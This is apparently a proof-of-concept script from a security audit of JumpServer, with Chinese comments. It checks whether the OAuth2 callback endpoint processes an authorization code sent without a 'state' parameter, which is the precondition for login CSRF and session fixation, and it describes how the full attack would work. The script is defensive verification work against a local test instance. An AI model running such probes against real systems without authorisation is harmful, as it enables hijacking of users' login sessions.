#!/usr/bin/env python3
"""
VULN-007 [High] OAuth2 客户端登录流程缺失 state 参数 -> 登录 CSRF / 会话固定

原理：OAuth2AuthRequestView.get() 发起授权请求时不生成/存储 state；
OAuth2AuthCallbackView.get() 回调时也不读取/校验 state 参数。
本 POC 无法拿到真实 OAuth2 IdP 的 code（依赖外部服务已配置），
因此只验证"回调端点在缺失/错误 state 时是否仍然被正常处理"这一核心缺陷。

判定方法：
- 若回调请求带 code 但不带 state 依然被当作正常授权码交换流程处理（进入 authenticate()
  分支而不是因缺少 state 直接 400），说明 state 防线确实不存在。

前置条件：
- 目标 JumpServer 已启用 OAuth2 认证后端（AUTH_OAUTH2=True），且有对应 urls 路由

参考：security_audit/FINAL_VULN_REPORT.md VULN-007
      security_audit/DYNAMIC_VERIFICATION_RESULTS.md 第七条（PARTIALLY_VERIFIED）
"""
import requests

BASE_URL = "http://127.0.0.1:18080"

# OAuth2 回调路由，需要与目标环境实际配置一致（常见为 /core/auth/oauth2/callback/）
CALLBACK_PATH = "/core/auth/oauth2/callback/"

FAKE_CODE = "attacker_supplied_or_leaked_auth_code"


def main():
    s = requests.Session()

    print(f"[*] Case A: 带 code 但不带 state 请求回调端点")
    r1 = s.get(
        f"{BASE_URL}{CALLBACK_PATH}",
        params={"code": FAKE_CODE},
        timeout=15,
        allow_redirects=False,
    )
    print(f"    GET {CALLBACK_PATH}?code=... -> {r1.status_code}")
    print(f"    Location: {r1.headers.get('Location')}")
    print(f"    body 片段: {r1.text[:200]!r}")

    print()
    print(f"[*] Case B: 不带任何参数请求回调端点（作为对照组）")
    r2 = s.get(f"{BASE_URL}{CALLBACK_PATH}", timeout=15, allow_redirects=False)
    print(f"    GET {CALLBACK_PATH} -> {r2.status_code}")
    print(f"    Location: {r2.headers.get('Location')}")

    print()
    print("[判定] 若 Case A 返回 302 且被正常导向到 authenticate(code=...) 处理分支")
    print("       （而不是因缺少 state 参数被直接拒绝/400），说明视图代码里确实不存在")
    print("       state 生成/存储/校验逻辑，登录 CSRF 防线缺失成立。")
    print("       完整的攻击利用（诱导受害者完成攻击者账号的授权，进而让受害者浏览器")
    print("       绑定/登录为攻击者身份）还需要一个真实可用的 OAuth2 IdP 配合，")
    print("       本 POC 仅验证回调端点本身没有 state 校验这一必要前提。")


if __name__ == "__main__":
    main()
